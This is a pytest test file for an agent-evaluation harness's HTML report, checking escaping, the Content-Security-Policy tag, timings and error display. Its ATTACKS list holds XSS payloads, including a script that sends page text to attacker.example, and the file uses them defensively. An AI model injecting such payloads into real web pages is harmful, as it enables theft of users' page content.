"""Spec for M2.5 Step 2: the HTML report. Content, and above all: agent text can't become markup."""

from html.parser import HTMLParser

import pytest
from test_store import make_record

from arl.checks import CheckResult
from arl.harness import CaseScore, RepeatResult
from arl.report import ALLOWED_TAGS, CSP, ReportData, render_report, write_report
from arl.signals import CaseSignals, RepeatEvidence, Signal
from arl.store import ToolCallRow

ATTACKS = [
    "<script>fetch('https://attacker.example/?d='+document.body.innerText)</script>",
    "<img src=x onerror=alert(1)>",
    '"><svg onload=alert(1)>',
    "</pre><a href='https://attacker.example'>click</a><pre>",
]
EVIL = " ".join(ATTACKS)


class Collector(HTMLParser):
    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.tags, self.attrs, self.text, self.starts = [], [], [], []

    def handle_starttag(self, tag, attrs):
        self.tags.append(tag)
        self.attrs.extend(attrs)
        self.starts.append((tag, attrs))

    def handle_startendtag(self, tag, attrs):
        self.handle_starttag(tag, attrs)

    def handle_data(self, data):
        self.text.append(data)


def parse(page):
    c = Collector()
    c.feed(page)
    return c


def tool(name, status, n):
    return ToolCallRow(f"toolu_{n}", "call", "RUN", name, None, None, status, "response", 120, None, None)


def rep(case_id, i, status, *, checks=(), stderr="", error=None, tools=(), n_calls=2, stdout=None):
    result = RepeatResult(case_id, i, f"01JDQ00000000000000000000{i}", status, tuple(checks),
                          0 if status == "passed" else 1, 5000.0, False, stderr, error, stdout)
    calls = [make_record(k, run_id=None, id=f"{case_id}{i}c{k}", total_ms=1000.0) for k in range(n_calls)]
    return RepeatEvidence(result, calls, list(tools))


def data(evidence, scores, signals, exit_code=1):
    return ReportData("evals/suites/pulse_arl.yaml", "2026-12-02T17:00:00.000Z", "2026-12-02T17:05:00.000Z",
                      exit_code, scores, evidence, signals)


GOOD = [rep("good", 1, "passed", tools=[tool("read_file", "ok", 1)]),
        rep("good", 2, "passed", tools=[tool("read_file", "ok", 2)])]
BAD = [rep("bad", 1, "failed", checks=[CheckResult("must_call", False, f"missing: {EVIL}")],
           tools=[tool(EVIL, "error", 3)]),
       rep("bad", 2, "crashed", stderr=f"Traceback: {EVIL}"),
       rep("bad", 3, "harness_error", error=f"cannot start agent: {EVIL}")]
SCORES = [CaseScore("good", 2, 2, 1.0, True, {"passed": 2}),
          CaseScore("bad", 2, 0, 0.0, False, {"failed": 1, "crashed": 1, "harness_error": 1})]
SIGNALS = {
    "good": CaseSignals([Signal("near_budget", "good", 1, "used 6 of 6 model calls")], path_comparable=False),
    "bad": CaseSignals([Signal("harness_errors", "bad", None, f"1 repeat could not be measured {EVIL}")], True),
}
PAGE_DATA = data(GOOD + BAD, SCORES, SIGNALS)


@pytest.fixture(scope="module")
def page():
    return render_report(PAGE_DATA)


# ------------------------------------------------------------------ security


def test_starts_as_an_html_document_with_the_csp_as_the_first_meta(page):
    assert page.lstrip().lower().startswith("<!doctype html>")
    parsed = parse(page)
    first_meta = parsed.tags.index("meta")
    assert parsed.tags[:first_meta + 1][-1] == "meta"
    metas = [dict(a) for t, a in parsed.starts if t == "meta"]
    assert metas[0].get("http-equiv", "").lower() == "content-security-policy"
    assert metas[0].get("content") == CSP


def test_only_allowed_tags_and_no_event_handlers(page):
    parsed = parse(page)
    assert set(parsed.tags) <= ALLOWED_TAGS, set(parsed.tags) - ALLOWED_TAGS
    assert not [name for name, _ in parsed.attrs if name.lower().startswith("on")]
    assert not [name for name, _ in parsed.attrs if name.lower() in ("href", "src", "action")]


def test_attack_text_is_shown_as_text(page):
    for attack in ATTACKS:
        assert attack not in page  # never raw
    visible = "".join(parse(page).text)
    assert "<script>fetch(" in visible  # ... but the reader can still SEE what the agent printed
    assert "onerror=alert(1)" in visible


def test_no_script_tag_anywhere(page):
    assert "<script" not in page.lower()


# ------------------------------------------------------------------ content


def test_header_and_exit_code(page):
    visible = " ".join(parse(page).text)
    assert "evals/suites/pulse_arl.yaml" in visible
    assert "at least one case failed" in visible  # exit code 1, explained


def test_summary_and_cases(page):
    visible = " ".join(parse(page).text)
    for word in ("good", "bad", "100%", "0%", "used 6 of 6 model calls", "must_call"):
        assert word in visible, word


def test_path_comparison_unavailable_is_said_out_loud(page):
    visible = " ".join(parse(page).text).lower()
    assert "path comparison unavailable" in visible


def test_unsteady_path_report_explains_strict_comparison():
    score = CaseScore("paths", 2, 2, 1.0, True, {"passed": 2})
    signals = {
        "paths": CaseSignals(
            [Signal("unsteady_path", "paths", None, "2 different tool paths")],
            path_comparable=True,
        )
    }
    page = render_report(data([], [score], signals, exit_code=0))
    visible = " ".join(parse(page).text).lower()
    assert "tool-path comparison is strict" in visible
    assert "different searches count as different paths even if they reach the same file" in visible


def test_model_time_and_wall_time_per_repeat(page):
    visible = " ".join(parse(page).text)
    assert "5.0 s" in visible  # wall time of a repeat
    assert "2.0 s" in visible  # model time: 2 calls x 1000 ms


def test_stderr_and_errors_are_shown_for_crashes_and_harness_errors(page):
    visible = " ".join(parse(page).text)
    assert "Traceback:" in visible
    assert "cannot start agent:" in visible


def test_stderr_is_shown_for_timeouts():
    timeout = rep("timed", 1, "timeout", stderr="last stderr line before timeout")
    score = CaseScore("timed", 1, 0, 0.0, False, {"timeout": 1})
    page = render_report(
        data(
            [timeout],
            [score],
            {"timed": CaseSignals([], path_comparable=True)},
        )
    )
    assert "last stderr line before timeout" in " ".join(parse(page).text)


def test_pre_call_crash_stdout_is_shown_but_agent_answers_are_not():
    crash = rep("auth", 1, "crashed", n_calls=0, stdout="Invalid bearer token")
    score = CaseScore("auth", 1, 0, 0.0, False, {"crashed": 1})
    page = render_report(
        data(
            [crash],
            [score],
            {"auth": CaseSignals([], path_comparable=True)},
        )
    )
    assert "Invalid bearer token" in " ".join(parse(page).text)

    answer = rep("answer", 1, "passed", n_calls=1, stdout="private agent answer")
    score = CaseScore("answer", 1, 1, 1.0, True, {"passed": 1})
    page = render_report(
        data(
            [answer],
            [score],
            {"answer": CaseSignals([], path_comparable=True)},
            exit_code=0,
        )
    )
    assert "private agent answer" not in " ".join(parse(page).text)


def test_empty_run_still_renders():
    page = render_report(data([], [], {}, exit_code=0))
    assert set(parse(page).tags) <= ALLOWED_TAGS
    assert "every case passed every valid repeat" in " ".join(parse(page).text)


# ------------------------------------------------------------------ writing


def test_write_report_is_atomic(tmp_path):
    target = tmp_path / "reports" / "run.html"
    write_report(target, "<!DOCTYPE html><p>one</p>")
    write_report(target, "<!DOCTYPE html><p>two</p>")
    assert target.read_text(encoding="utf-8") == "<!DOCTYPE html><p>two</p>"
    assert [p.name for p in target.parent.iterdir()] == ["run.html"]  # no temp files left


def test_failed_write_keeps_the_old_report(tmp_path, monkeypatch):
    target = tmp_path / "run.html"
    write_report(target, "old")

    def broken_replace(src, dst):
        raise OSError("disk full")

    monkeypatch.setattr("os.replace", broken_replace)
    with pytest.raises(OSError):
        write_report(target, "new")
    assert target.read_text(encoding="utf-8") == "old"
    assert [p.name for p in tmp_path.iterdir()] == ["run.html"]  # temp file cleaned up
